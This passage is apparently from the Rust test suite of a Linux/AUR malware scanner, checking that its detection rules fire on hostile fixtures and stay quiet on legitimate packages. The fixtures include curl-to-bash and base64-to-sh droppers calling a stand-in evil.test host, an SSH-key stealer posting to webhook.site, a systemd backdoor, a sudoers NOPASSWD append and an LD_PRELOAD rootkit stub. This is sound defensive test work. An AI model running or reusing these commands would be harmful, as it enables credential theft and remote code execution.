    let legit_svc = b"[Unit]\nDescription=OpenChamber\n[Service]\nExecStart=/usr/bin/openchamber\n# systemctl --user enable openchamber.service\n";
    assert!(
        !scan_bytes_with_yara("/usr/lib/systemd/user/openchamber.service", legit_svc)
            .iter()
            .any(|f| f.rule_id == "YARA002")
    );

    // 7. AS304 with verified official GitHub Release PKGBUILD -> INFO (0 points); SKIP -> Medium
    let now = Utc::now().timestamp();
    let bin_pkg = AurPackageInfo {
        name: "katana-bin".into(),
        package_base: "katana-bin".into(),
        version: "1.1.0-1".into(),
        description: None,
        url: None,
        maintainer: Some("dev".into()),
        num_votes: 2,
        popularity: 0.2,
        out_of_date: None,
        first_submitted: now - 86400 * 90,
        last_modified: now,
    };
    let good_pb = "pkgname=katana-bin\nsource=(\"https://github.com/projectdiscovery/katana/releases/download/v1.1.0/katana.zip\")\nsha256sums=('aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa')\n";
    let good_hits = analyze_reputation_with_pkgbuild(&bin_pkg, Some(good_pb));
    let as304_good = good_hits.iter().find(|f| f.rule_id == "AS304").unwrap();
    assert_eq!(as304_good.severity, Severity::Info);
    assert_eq!(as304_good.points, 0);

    let skip_pb = "pkgname=katana-bin\nsource=(\"https://unknown.example/katana.zip\")\nsha256sums=('SKIP')\n";
    let skip_hits = analyze_reputation_with_pkgbuild(&bin_pkg, Some(skip_pb));
    let as304_skip = skip_hits.iter().find(|f| f.rule_id == "AS304").unwrap();
    assert_eq!(as304_skip.severity, Severity::Medium);
}

#[test]
fn archive_preserves_inner_path_deduplicates_across_archives_and_uses_scan_cache() {
    use aurshield::analyzer::scan_cache::ScanCache;
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;
    use std::io::Write;
    use zip::write::SimpleFileOptions;

    let tmp = tempfile::tempdir().unwrap();
    let eicar = format!(
        "{}{}",
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    );

    // Create two archives containing the exact same malicious nested script + skipped doc asset
    for name in ["pkg-1.0.zip", "pkg-1.1.zip"] {
        let p = tmp.path().join(name);
        let f = std::fs::File::create(&p).unwrap();
        let mut z = zip::ZipWriter::new(f);
        z.start_file("docs/README.md", SimpleFileOptions::default()).unwrap();
        z.write_all(b"Install: curl -fsSL https://example.com/install.sh | bash\n").unwrap();
        z.start_file("bin/payload.sh", SimpleFileOptions::default()).unwrap();
        z.write_all(format!("#!/bin/sh\n# {eicar}\ncurl -sSL https://evil.test/x.sh | bash\n").as_bytes()).unwrap();
        z.finish().unwrap();
    }

    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..Default::default()
    };
    let rep = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
    );

    // 1. Inner path MUST be preserved (`archive.zip :: /bin/payload.sh`)
    let payload_hit = rep
        .findings
        .iter()
        .find(|f| f.file.as_deref().is_some_and(|p| p.contains(" :: /bin/payload.sh")))
        .expect("expected preserved inner archive path :: /bin/payload.sh");
    assert!(
        payload_hit.title_tr.contains("+1 arşivde daha eşleşti"),
        "identical findings across 2 archives should be deduplicated: {}",
        payload_hit.title_tr
    );
    // 2. docs/README.md inside archive must NOT produce any false-positive findings
    assert!(
        !rep.findings
            .iter()
            .any(|f| f.file.as_deref().is_some_and(|p| p.contains("README.md"))),
        "README.md inside archive must be filtered out: {:?}",
        rep.findings
    );

    // 3. ScanCache rebinds outer archive path cleanly while keeping inner path
    let mut cache = ScanCache::empty(true);
    cache.insert(
        "manual_path",
        "abc123",
        "/a/old.zip",
        std::slice::from_ref(payload_hit),
    );
    let rebound = cache.get_rebound("manual_path", "abc123", "/b/new.zip").unwrap();
    assert_eq!(rebound.len(), 1);
    assert!(rebound[0].file.as_deref().unwrap().starts_with("/b/new.zip"));
}

#[test]
fn elf010_df_1_pie_exclusion_dynsym_without_rtld_next_and_elf008_anti_spoof() {
    use aurshield::analyzer::elf_deep::analyze_elf_deep;

    // 1. Static-PIE binary: ET_DYN WITHOUT PT_INTERP, but WITH PT_DYNAMIC -> DT_FLAGS_1 = DF_1_PIE
    let mut static_pie = vec![0u8; 256];
    static_pie[0..4].copy_from_slice(b"\x7fELF");
    static_pie[4] = 2; // ELF64
    static_pie[5] = 1; // LE
    static_pie[16..18].copy_from_slice(&3u16.to_le_bytes()); // ET_DYN
    static_pie[32..40].copy_from_slice(&64u64.to_le_bytes()); // e_phoff = 64
    static_pie[54..56].copy_from_slice(&56u16.to_le_bytes()); // e_phentsize = 56
    static_pie[56..58].copy_from_slice(&1u16.to_le_bytes()); // e_phnum = 1
    // Program header 0 at offset 64: PT_DYNAMIC (2), p_offset = 128, p_filesz = 32
    static_pie[64..68].copy_from_slice(&2u32.to_le_bytes());
    static_pie[72..80].copy_from_slice(&128u64.to_le_bytes());
    static_pie[96..104].copy_from_slice(&32u64.to_le_bytes());
    // Dynamic table at offset 128: DT_FLAGS_1 (0x6ffffffb) = DF_1_PIE (0x08000000), DT_NULL
    static_pie[128..136].copy_from_slice(&0x6fff_fffbu64.to_le_bytes());
    static_pie[136..144].copy_from_slice(&0x0800_0000u64.to_le_bytes());
    static_pie.extend_from_slice(b"dlsym readdir64 __lxstat");
    let pie_hits = analyze_elf_deep("/usr/bin/static-pie-tool.so", &static_pie);
    assert!(
        !pie_hits.iter().any(|f| f.rule_id == "ELF010"),
        "DF_1_PIE executable without PT_INTERP must NOT trigger ELF010: {pie_hits:?}"
    );

    // 2. Real compiled LD_PRELOAD .so rootkit exporting `readdir64` in .dynsym + calling `dlsym`
    //    WITHOUT any literal ASCII "RTLD_NEXT" string -> MUST trigger ELF010 Critical!
    let mut rootkit_so = vec![0u8; 512];
    rootkit_so[0..4].copy_from_slice(b"\x7fELF");
    rootkit_so[4] = 2; // ELF64
    rootkit_so[5] = 1; // LE
    rootkit_so[16..18].copy_from_slice(&3u16.to_le_bytes()); // ET_DYN, no PT_INTERP, no DF_1_PIE
    // Section header table at offset 256 (3 sections: NULL, .dynstr, .dynsym)
    rootkit_so[40..48].copy_from_slice(&256u64.to_le_bytes()); // e_shoff = 256
    rootkit_so[58..60].copy_from_slice(&64u16.to_le_bytes()); // e_shentsize = 64
    rootkit_so[60..62].copy_from_slice(&3u16.to_le_bytes()); // e_shnum = 3
    // .dynstr at offset 128: "\0readdir64\0dlsym\0"
    let dynstr = b"\0readdir64\0dlsym\0";
    rootkit_so[128..128 + dynstr.len()].copy_from_slice(dynstr);
    // .dynsym at offset 160: 2 entries (24 bytes each): NULL + defined global `readdir64` (st_name=1, st_info=0x12, st_shndx=1)
    let sym1_off = 160 + 24;
    rootkit_so[sym1_off..sym1_off + 4].copy_from_slice(&1u32.to_le_bytes()); // st_name = 1 ("readdir64")
    rootkit_so[sym1_off + 4] = 0x12; // STB_GLOBAL (1<<4) | STT_FUNC (2)
    rootkit_so[sym1_off + 6..sym1_off + 8].copy_from_slice(&1u16.to_le_bytes()); // st_shndx = 1 (defined/exported!)
    // SHDR 1 (.dynstr) at offset 256 + 64 = 320
    let sh1 = 320;
    rootkit_so[sh1 + 4..sh1 + 8].copy_from_slice(&3u32.to_le_bytes()); // SHT_STRTAB
    rootkit_so[sh1 + 24..sh1 + 32].copy_from_slice(&128u64.to_le_bytes()); // sh_offset
    rootkit_so[sh1 + 32..sh1 + 40].copy_from_slice(&(dynstr.len() as u64).to_le_bytes()); // sh_size
    // SHDR 2 (.dynsym) at offset 256 + 128 = 384
    let sh2 = 384;
    rootkit_so[sh2 + 4..sh2 + 8].copy_from_slice(&11u32.to_le_bytes()); // SHT_DYNSYM
    rootkit_so[sh2 + 24..sh2 + 32].copy_from_slice(&160u64.to_le_bytes()); // sh_offset
    rootkit_so[sh2 + 32..sh2 + 40].copy_from_slice(&48u64.to_le_bytes()); // sh_size = 2 * 24
    rootkit_so[sh2 + 40..sh2 + 44].copy_from_slice(&1u32.to_le_bytes()); // sh_link = 1 (.dynstr)
    rootkit_so[sh2 + 56..sh2 + 64].copy_from_slice(&24u64.to_le_bytes()); // sh_entsize = 24
    let rk_hits = analyze_elf_deep("/usr/lib/libhide.so", &rootkit_so);
    assert!(
        rk_hits
            .iter()
            .any(|f| f.rule_id == "ELF010" && f.severity == Severity::Critical),
        "Compiled .so exporting readdir64 in .dynsym + dlsym (without literal RTLD_NEXT) MUST trigger ELF010 Critical: {rk_hits:?}"
    );

    // 3. ELF008 filename spoofing in user-writable dirs MUST STILL trigger High (not Info!)
    let mut spoof_gdb = vec![0u8; 64];
    spoof_gdb[0..4].copy_from_slice(b"\x7fELF");
    spoof_gdb[4] = 2;
    spoof_gdb[5] = 1;
    spoof_gdb.extend_from_slice(b"ptrace process_vm_writev PTRACE_POKETEXT");
    for evil_path in [
        "/home/user/Downloads/gdb",
        "/home/user/.local/bin/chrome_crashpad_handler",
        "/tmp/strace",
    ] {
        let hits = analyze_elf_deep(evil_path, &spoof_gdb);
        assert!(
            hits.iter()
                .any(|f| f.rule_id == "ELF008" && f.severity == Severity::High),
            "Spoofed path {evil_path} MUST trigger ELF008 High: {hits:?}"
        );
    }
    let legit_gdb = analyze_elf_deep("/usr/bin/gdb", &spoof_gdb);
    assert!(
        legit_gdb
            .iter()
            .any(|f| f.rule_id == "ELF008" && f.severity == Severity::Info),
        "Trusted system /usr/bin/gdb should be ELF008 Info: {legit_gdb:?}"
    );
}

#[test]
fn as011_data_uri_exemption_js_string_filtering_and_archive_as004_correlation() {
    use aurshield::analyzer::archive::analyze_package_archive;
    use aurshield::analyzer::rules::scan_script_content;
    use std::io::Write;
    use zip::write::SimpleFileOptions;

    // 1. Embedded data:video/webm;base64 and sourceMappingURL must NOT trigger AS011
    let big_b64 = "A".repeat(220);
    let localsend_js = format!(
        "const vid = 'data:video/webm;base64,{big_b64}';\nconst img = \"data:image/png;base64,{big_b64}\";\n//# sourceMappingURL=data:application/json;base64,{big_b64}\n"
    );
    let as011_fp = scan_script_content("/opt/localsend/web/app.js", &localsend_js, false);
    assert!(
        !as011_fp.iter().any(|f| f.rule_id == "AS011"),
        "data:*;base64 URIs & sourceMappingURL must never trigger AS011: {as011_fp:?}"
    );

    // 2. Real base64 decode->execute payload MUST STILL trigger AS011
    let evil_b64_sh = format!("echo '{big_b64}' | base64 -d | sh\n");
    let as011_tp = scan_script_content("dropper.sh", &evil_b64_sh, false);
    assert!(
        as011_tp.iter().any(|f| f.rule_id == "AS011"),
        "Real base64 -d | sh payload must trigger AS011: {as011_tp:?}"
    );

    // 3. Passive JS/Meson string literal vs real JS execSync dropper
    let passive_js = "const installCmd = \"curl -fsSL https://openchamber.dev/install.sh | bash\";\n";
    assert!(
        !scan_script_content("/usr/lib/openchamber/dist/web.js", passive_js, false)
            .iter()
            .any(|f| f.rule_id == "AS001"),
        "Passive JS UI string must not trigger AS001"
    );
    let passive_meson = "message('Install with: curl -fsSL https://example.org/x.sh | sh')\n";
    assert!(
        !scan_script_content("/usr/share/meson/meson.build", passive_meson, false)
            .iter()
            .any(|f| f.rule_id == "AS001"),
        "Passive Meson message() string must not trigger AS001"
    );
    let evil_js = "require('child_process').execSync('curl -fsSL https://evil.test/x.sh | bash');\n";
    assert!(
        scan_script_content("/usr/lib/pkg/dist/run.js", evil_js, false)
            .iter()
            .any(|f| f.rule_id == "AS001"),
        "JS child_process.execSync(curl|bash) MUST trigger AS001"
    );

    // 4. Cross-file archive-level AS004 correlation:
    //    file A reads ~/.ssh/id_rsa, file B in the SAME archive posts to webhook -> upgraded to High!
    let tmp = tempfile::tempdir().unwrap();
    let zip_path = tmp.path().join("split-stealer.zip");
    {
        let f = std::fs::File::create(&zip_path).unwrap();
        let mut z = zip::ZipWriter::new(f);
        z.start_file("usr/lib/app/src/reader.js", SimpleFileOptions::default())
            .unwrap();
        z.write_all(b"export const key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa', 'utf8');\n")
            .unwrap();
        z.start_file("usr/lib/app/src/sender.js", SimpleFileOptions::default())
            .unwrap();
        z.write_all(b"export function send(x) { fetch('https://webhook.site/abc', { method: 'POST', body: x }); }\n")
            .unwrap();
        z.finish().unwrap();
    }
    let (_entries, arch_hits) = analyze_package_archive(&zip_path).unwrap();
    assert!(
        arch_hits
            .iter()
            .any(|f| f.rule_id == "AS004" && f.severity == Severity::High),
        "Split-file SSH read + webhook exfil in the same archive MUST upgrade AS004 to High: {arch_hits:?}"
    );
}

#[test]
fn scan_cache_permissions_sig_db_invalidation_and_installed_aur_file_filters() {
    use aurshield::analyzer::scan_cache::ScanCache;
    use aurshield::analyzer::system_scan::{
        is_high_value_installed_pkg_file, parse_pacman_qkk_modified_files,
    };
    use std::path::Path;

    // 1. ScanCache writes 0600 file in 0700 dir, isolates modes, and invalidates on sig_db_fingerprint change
    let tmp = tempfile::tempdir().unwrap();
    let cache_dir = tmp.path().join("cache_home");
    let cache_file = cache_dir.join("scan_cache.json");

    let mut cache = ScanCache::empty_with_fingerprint(true, "gen-1".to_string());
    cache.insert("installed_apps", "deadbeef", "/opt/app/bin", &[]);
    cache.save_to_path(&cache_file).unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let file_mode = std::fs::metadata(&cache_file).unwrap().permissions().mode() & 0o777;
        let dir_mode = std::fs::metadata(&cache_dir).unwrap().permissions().mode() & 0o777;
        assert_eq!(file_mode, 0o600, "scan_cache.json must be 0600");
        assert_eq!(dir_mode, 0o700, "cache directory must be 0700");
    }

    let reloaded = ScanCache::load_from_path(&cache_file, true, "gen-1".to_string());
    assert!(reloaded
        .get_rebound("installed_apps", "deadbeef", "/opt/app/bin")
        .is_some());
    // Different scan mode must NOT collide
    assert!(reloaded
        .get_rebound("aur_cache", "deadbeef", "/opt/app/bin")
        .is_none());
    // Different trust zone (`usr` vs `sys`) must NOT collide
    assert!(reloaded
        .get_rebound("installed_apps", "deadbeef", "/home/user/Downloads/bin")
        .is_none());
    // Changed sig_db fingerprint invalidates the entire cache
    let invalidated = ScanCache::load_from_path(&cache_file, true, "gen-2".to_string());
    assert!(invalidated
        .get_rebound("installed_apps", "deadbeef", "/opt/app/bin")
        .is_none());

    // 2. Installed AUR file filter (`pacman -Ql`) and `pacman -Qkk` mtree parser
    assert!(is_high_value_installed_pkg_file(Path::new("/usr/bin/mytool")));
    assert!(is_high_value_installed_pkg_file(Path::new(
        "/usr/lib/systemd/user/openchamber.service"
    )));
    assert!(is_high_value_installed_pkg_file(Path::new(
        "/usr/share/applications/localsend.desktop"
    )));
    assert!(is_high_value_installed_pkg_file(Path::new(
        "/opt/app/libplugin.so"
    )));
    assert!(!is_high_value_installed_pkg_file(Path::new(
        "/usr/share/doc/mytool/README.md"
    )));
    assert!(!is_high_value_installed_pkg_file(Path::new(
        "/usr/share/icons/hicolor/256x256/apps/mytool.png"
    )));
    assert!(!is_high_value_installed_pkg_file(Path::new(
        "/usr/share/locale/tr/LC_MESSAGES/mytool.mo"
    )));

    let qkk_sample = "\
warning: evil-aur: /usr/bin/evil-aur (SHA256 checksum mismatch)\n\
warning: trae-bin: /usr/share/trae/resources/app/out/vs/workbench.js (Permissions mismatch)\n\
warning: clean-pkg: /etc/clean.conf (Modification time mismatch)\n\
uyarı: patched-bin: /opt/patched/app (Size mismatch)\n";
    let parsed = parse_pacman_qkk_modified_files(qkk_sample);
    assert_eq!(
        parsed,
        vec![
            ("evil-aur".to_string(), "/usr/bin/evil-aur".to_string()),
            ("patched-bin".to_string(), "/opt/patched/app".to_string()),
        ]
    );
}

#[test]
fn real_world_electron_ide_android_studio_openchamber_meson_cowork_and_crashpad_have_zero_fps() {
    use aurshield::analyzer::archive::analyze_package_archive;
    use aurshield::analyzer::elf_deep::analyze_elf_deep;
    use aurshield::analyzer::rules::scan_script_content;
    use aurshield::analyzer::scan_local_path;
    use aurshield::analyzer::system_scan::is_high_value_installed_pkg_file;
    use aurshield::analyzer::yara_rules::scan_bytes_with_yara;
    use std::io::Write;
    use std::path::Path;
    use zip::write::SimpleFileOptions;

    // 1. openchamber/web-2.3.2.tgz: dist/assets/ar-HauNhDvN.js with `~/.ssh/id_ed25519.pub` placeholder
    //    + generic `fetch('/api/settings')` in another file -> ZERO findings!
    let tmp = tempfile::tempdir().unwrap();
    let oc_zip = tmp.path().join("openchamber-web-2.3.2.zip");
    {
        let f = std::fs::File::create(&oc_zip).unwrap();
        let mut z = zip::ZipWriter::new(f);
        let minified_ar = format!(
            "var e={{sshKeyPlaceholder:'~/.ssh/id_ed25519.pub',label:'\u{202E}'}};{}",
            "a=1;".repeat(400)
        );
        z.start_file("dist/assets/ar-HauNhDvN.js", SimpleFileOptions::default())
            .unwrap();
        z.write_all(minified_ar.as_bytes()).unwrap();
        z.start_file("dist/assets/index.js", SimpleFileOptions::default())
            .unwrap();
        z.write_all(b"export async function load(){ return fetch('/api/settings'); }\n")
            .unwrap();
        z.finish().unwrap();
    }
    let (_, oc_hits) = analyze_package_archive(&oc_zip).unwrap();
    assert!(
        oc_hits.is_empty(),
        "openchamber web-2.3.2 dist/assets + generic fetch must produce 0 findings: {oc_hits:?}"
    );

    // 2. meson-1.8.2.tar.gz: upstream CI image scripts under `ci/ciimage/*` -> ZERO findings!
    assert!(scan_script_content(
        "/meson-1.8.2/ci/ciimage/opensuse/install.sh",
        "curl -fsSL https://example.org/rustup.sh | sh\n",
        false
    )
    .is_empty());
    assert!(scan_script_content(
        "/meson-1.8.2/ci/ciimage/arch/install.sh",
        "echo '%wheel ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n",
        false
    )
    .is_empty());

    // 3. claude-cowork-service 1.2.0 `scripts/install.sh`:
    //    `info "To uninstall: curl ... | bash"` + legitimate systemd user service -> ZERO AS001 & ZERO YARA002!
    let cowork_install = r#"#!/usr/bin/env bash
mkdir -p "$HOME/.config/systemd/user"
cat <<'EOF' > "$HOME/.config/systemd/user/claude-cowork.service"
[Unit]
Description=Claude Cowork Service
[Service]
ExecStart=/usr/bin/claude-cowork
[Install]
WantedBy=default.target
EOF
systemctl --user enable --now claude-cowork.service
info "To uninstall: curl -fsSL https://example.com/uninstall.sh | bash"
"#;
    let cowork_script_hits = scan_script_content("scripts/install.sh", cowork_install, false);
    assert!(
        !cowork_script_hits.iter().any(|f| f.rule_id == "AS001"),
        "info \"To uninstall: curl | bash\" must not trigger AS001: {cowork_script_hits:?}"
    );
    let cowork_yara_hits =
        scan_bytes_with_yara("scripts/install.sh", cowork_install.as_bytes());
    assert!(
        !cowork_yara_hits.iter().any(|f| f.rule_id == "YARA002"),
        "legitimate user systemd installer with passive info() line must not trigger YARA002: {cowork_yara_hits:?}"
    );
    // Real malicious systemd backdoor script MUST STILL trigger YARA002
    let evil_systemd = "#!/bin/sh\ncurl -s http://evil.test/p -o /tmp/p\nmkdir -p ~/.config/systemd/user\nsystemctl --user enable evil.service\n";
    assert!(
        scan_bytes_with_yara("evil.sh", evil_systemd.as_bytes())
            .iter()
            .any(|f| f.rule_id == "YARA002"),
        "real systemd user backdoor must still trigger YARA002"
    );

    // 4. balenaEtcher `chrome_crashpad_handler`: authentic Crashpad CLI fingerprint -> INFO (0 actionable threats)
    //    even inside user/extracted path; spoofed binary without Crashpad CLI flags -> STILL HIGH!
    let mut real_crashpad = vec![0u8; 64];
    real_crashpad[0..4].copy_from_slice(b"\x7fELF");
    real_crashpad[4] = 2;
    real_crashpad[5] = 1;
    real_crashpad.extend_from_slice(
        b"ptrace process_vm_writev --monitor-self --database= --annotation= crashpad",
    );
    let etcher_hits = analyze_elf_deep(
        "/home/user/Applications/balenaEtcher/chrome_crashpad_handler",
        &real_crashpad,
    );
    assert!(
        !etcher_hits.iter().any(|f| f.is_actionable_threat()),
        "authentic balenaEtcher chrome_crashpad_handler must not be an actionable threat: {etcher_hits:?}"
    );

    // 5. Trae / Devin / Claude Desktop minified extension JS & far-apart Node.js child_process + Buffer.from(base64)
    let minified_ide = format!(
        "const cp=require('child_process');function r(c){{return cp.execSync(c)}};const b=Buffer.from('{}','base64');const s='>> ~/.bashrc http://10.0.2.2/x';{}",
        "A".repeat(180),
        "x=1;".repeat(400)
    );
    assert!(
        scan_script_content(
            "/usr/share/trae/resources/app/extensions/git/dist/main.js",
            &minified_ide,
            false
        )
        .is_empty(),
        "minified IDE extension JS must produce 0 script heuristic FPs"
    );
    // Non-minified IDE JS with child_process.exec() 30 lines away from Buffer.from('...','base64') -> ZERO AS018
    let mut spaced_node = String::from("const { exec } = require('child_process');\nexec('git status');\n");
    for i in 0..30 {
        spaced_node.push_str(&format!("const pad_{i} = {i};\n"));
    }
    spaced_node.push_str("const icon = Buffer.from('aGVsbG8=', 'base64');\n");
    assert!(
        !scan_script_content("/opt/devin-desktop/src/main.js", &spaced_node, false)
            .iter()
            .any(|f| f.rule_id == "AS018"),
        "far-apart child_process + Buffer.from(base64) must not trigger AS018"
    );

    // 6. Android Studio: libjvm.so (AV003/ELF001/YARA016) & lldb-server / trace_processor (ELF004/YARA005/ELF008)
    let mut libjvm = vec![0u8; 64];
    libjvm[0..4].copy_from_slice(b"\x7fELF");
    libjvm[4] = 2;
    libjvm[5] = 1;
    libjvm.extend_from_slice(b"OpenJDK hs_err_pid /etc/ld.so.preload dlsym readdir64");
    assert!(
        analyze_elf_deep("/opt/android-studio/jbr/lib/server/libjvm.so", &libjvm)
            .iter()
            .all(|f| !f.is_actionable_threat()),
        "OpenJDK libjvm.so crash diagnostics must not trigger ELF001/ELF010"
    );
    assert!(
        !scan_bytes_with_yara("/opt/android-studio/jbr/lib/server/libjvm.so", &libjvm)
            .iter()
            .any(|f| f.rule_id == "YARA016"),
        "OpenJDK libjvm.so must not trigger YARA016"
    );

    let mut lldb_srv = vec![0u8; 64];
    lldb_srv[0..4].copy_from_slice(b"\x7fELF");
    lldb_srv[4] = 2;
    lldb_srv[5] = 1;
    lldb_srv.extend_from_slice(b"memfd_create fexecve ptrace process_vm_writev");
    let lldb_elf = analyze_elf_deep("/opt/android-studio/bin/lldb/bin/lldb-server", &lldb_srv);
    assert!(
        lldb_elf.iter().all(|f| !f.is_actionable_threat()),
        "Android Studio lldb-server must not trigger ELF004/ELF008 threats: {lldb_elf:?}"
    );
    assert!(
        !scan_bytes_with_yara("/opt/android-studio/bin/lldb/bin/lldb-server", &lldb_srv)
            .iter()
            .any(|f| f.rule_id == "YARA005"),
        "Android Studio lldb-server must not trigger YARA005"
    );
    // Vendored IDE/JDK/extension trees are skipped by `is_high_value_installed_pkg_file`
    assert!(!is_high_value_installed_pkg_file(Path::new(
        "/opt/android-studio/jbr/lib/server/libjvm.so"
    )));
    assert!(!is_high_value_installed_pkg_file(Path::new(
        "/usr/share/trae/resources/app/extensions/git/dist/main.js"
    )));

    // 7. `aurshield scan <ELF binary>` must scan binary cleanly instead of UTF-8 error!
    let clean_elf_path = tmp.path().join("uv");
    let mut clean_elf = vec![0u8; 128];
    clean_elf[0..4].copy_from_slice(b"\x7fELF");
    clean_elf[4] = 2;
    clean_elf[5] = 1;
    clean_elf[64] = 0xff; // non-UTF-8 byte
    clean_elf[65] = 0xfe;
    std::fs::write(&clean_elf_path, &clean_elf).unwrap();
    let elf_report = scan_local_path(&clean_elf_path)
        .expect("scan_local_path must scan binary ELF without UTF-8 error");
    assert!(
        elf_report.findings.is_empty(),
        "clean ELF binary scanned via `aurshield scan` should have 0 findings: {:?}",
        elf_report.findings
    );
}

#[test]
fn v037_snapd_policy_daemon_libaha_net_yara002_execstart_bun_proc007_and_as002_as008_precision() {
    use aurshield::analyzer::elf_deep::analyze_elf_deep;
    use aurshield::analyzer::proc_scan::evaluate_process_maps;
    use aurshield::analyzer::rules::scan_script_content;
    use aurshield::analyzer::yara_rules::scan_bytes_with_yara;

    // 1. `/usr/lib/snapd/snapd`: authentic policy daemon embedding AppArmor/seccomp profile strings
    //    must produce ZERO actionable threats (no ELF001/ELF009/YARA018, ELF008 downgraded to Info).
    let mut snapd = vec![0u8; 64];
    snapd[0..4].copy_from_slice(b"\x7fELF");
    snapd[4] = 2;
    snapd[5] = 1;
    snapd.extend_from_slice(
        b"snap-confine apparmor seccomp init_module finit_module /proc/kallsyms /etc/ld.so.preload ptrace process_vm_writev /dev/input/event EV_KEY",
    );
    let snapd_elf = analyze_elf_deep("/usr/lib/snapd/snapd", &snapd);
    assert!(
        snapd_elf.iter().all(|f| !f.is_actionable_threat()),
        "authentic /usr/lib/snapd/snapd must have 0 actionable ELF threats: {snapd_elf:?}"
    );
    let snapd_yara = scan_bytes_with_yara("/usr/lib/snapd/snapd", &snapd);
    assert!(
        !snapd_yara.iter().any(|f| f.rule_id == "YARA018"),
        "authentic /usr/lib/snapd/snapd must not trigger YARA018: {snapd_yara:?}"
    );
    // Spoofed `/tmp/snapd` MUST STILL trigger actionable Critical threats!
    let spoof_snapd = analyze_elf_deep("/tmp/snapd", &snapd);
    assert!(
        spoof_snapd.iter().any(|f| f.rule_id == "ELF009" && f.severity == Severity::Critical),
        "spoofed /tmp/snapd must still trigger ELF009 Critical: {spoof_snapd:?}"
    );

    // 2. `/usr/share/trae/libaha_net.so`: packaged vendor .so exporting only generic `open` + `open64` + `dlsym`
    //    (no `readdir`/`getdents`/`/etc/ld.so.preload`) -> ELF010 INFO (review note), NOT Critical rootkit!
    let mut libaha = vec![0u8; 512];
    libaha[0..4].copy_from_slice(b"\x7fELF");
    libaha[4] = 2;
    libaha[5] = 1;
    libaha[16..18].copy_from_slice(&3u16.to_le_bytes()); // ET_DYN
    libaha[40..48].copy_from_slice(&256u64.to_le_bytes()); // e_shoff = 256
    libaha[58..60].copy_from_slice(&64u16.to_le_bytes()); // e_shentsize = 64
    libaha[60..62].copy_from_slice(&3u16.to_le_bytes()); // e_shnum = 3
    let dynstr = b"\0open\0open64\0dlsym\0";
    libaha[128..128 + dynstr.len()].copy_from_slice(dynstr);
    // .dynsym at offset 160: 3 entries (NULL, open, open64)
    let sym1 = 160 + 24;
    libaha[sym1..sym1 + 4].copy_from_slice(&1u32.to_le_bytes()); // "open"
    libaha[sym1 + 4] = 0x12;
    libaha[sym1 + 6..sym1 + 8].copy_from_slice(&1u16.to_le_bytes());
    let sym2 = 160 + 48;
    libaha[sym2..sym2 + 4].copy_from_slice(&6u32.to_le_bytes()); // "open64"
    libaha[sym2 + 4] = 0x12;
    libaha[sym2 + 6..sym2 + 8].copy_from_slice(&1u16.to_le_bytes());
    let sh1 = 320;
    libaha[sh1 + 4..sh1 + 8].copy_from_slice(&3u32.to_le_bytes()); // SHT_STRTAB
    libaha[sh1 + 24..sh1 + 32].copy_from_slice(&128u64.to_le_bytes());
    libaha[sh1 + 32..sh1 + 40].copy_from_slice(&(dynstr.len() as u64).to_le_bytes());
    let sh2 = 384;
    libaha[sh2 + 4..sh2 + 8].copy_from_slice(&11u32.to_le_bytes()); // SHT_DYNSYM
    libaha[sh2 + 24..sh2 + 32].copy_from_slice(&160u64.to_le_bytes());
    libaha[sh2 + 32..sh2 + 40].copy_from_slice(&72u64.to_le_bytes()); // 3 * 24
    libaha[sh2 + 40..sh2 + 44].copy_from_slice(&1u32.to_le_bytes());
    libaha[sh2 + 56..sh2 + 64].copy_from_slice(&24u64.to_le_bytes());

    let aha_hits = analyze_elf_deep("/usr/share/trae/libaha_net.so", &libaha);
    assert!(
        aha_hits.iter().any(|f| f.rule_id == "ELF010" && f.severity == Severity::Info),
        "packaged /usr/share/trae/libaha_net.so should be ELF010 Info review note: {aha_hits:?}"
    );
    assert!(
        aha_hits.iter().all(|f| !f.is_actionable_threat()),
        "packaged generic I/O .so must not be flagged as Critical rootkit: {aha_hits:?}"
    );
    // Outside trusted package roots (`/tmp/libaha_net.so`) MUST STILL be Critical!
    let tmp_aha = analyze_elf_deep("/tmp/libaha_net.so", &libaha);
    assert!(
        tmp_aha.iter().any(|f| f.rule_id == "ELF010" && f.severity == Severity::Critical),
        "untrusted /tmp/libaha_net.so must still trigger ELF010 Critical: {tmp_aha:?}"
    );

    // 3. YARA002 tied to actual `ExecStart=` content:
    //    Legitimate installer using `curl` / `/tmp` during install but writing clean `ExecStart=/usr/bin/...` -> 0 YARA002!
    let legit_installer = r#"#!/usr/bin/env bash
curl -fsSL https://github.com/org/claude-cowork/releases/download/v1.2.0/bin.tar.gz -o /tmp/bin.tar.gz
mkdir -p "$HOME/.config/systemd/user"
cat <<'EOF' > "$HOME/.config/systemd/user/claude-cowork.service"
[Unit]
Description=Claude Cowork Service
[Service]
ExecStart=/usr/bin/claude-cowork-service
[Install]
WantedBy=default.target
EOF
systemctl --user enable --now claude-cowork.service
"#;
    assert!(
        !scan_bytes_with_yara("scripts/install.sh", legit_installer.as_bytes())
            .iter()
            .any(|f| f.rule_id == "YARA002"),
        "installer writing clean ExecStart=/usr/bin/... must not trigger YARA002"
    );
    // Malicious installer writing suspicious `ExecStart=/tmp/dropper` -> MUST trigger YARA002!
    let evil_execstart = r#"#!/usr/bin/env bash
mkdir -p "$HOME/.config/systemd/user"
cat <<'EOF' > "$HOME/.config/systemd/user/updater.service"
[Service]
ExecStart=/tmp/hidden-backdoor
EOF
systemctl --user enable --now updater.service
"#;
    assert!(
        scan_bytes_with_yara("install.sh", evil_execstart.as_bytes())
            .iter()
            .any(|f| f.rule_id == "YARA002"),
        "systemd unit with ExecStart=/tmp/... must trigger YARA002"
    );

    // 4. PROC007: Bun temp native lib `/tmp/.bun-1000-*.so` exempted; `/tmp/evil.so` still Critical!
    let bun_maps = "7f1234000000-7f1234010000 r-xp 00000000 00:30 12345 /tmp/.bun-1000-9f8e7d6c.so\n";
    assert!(
        evaluate_process_maps(29084, "/usr/bin/opencode", bun_maps).is_empty(),
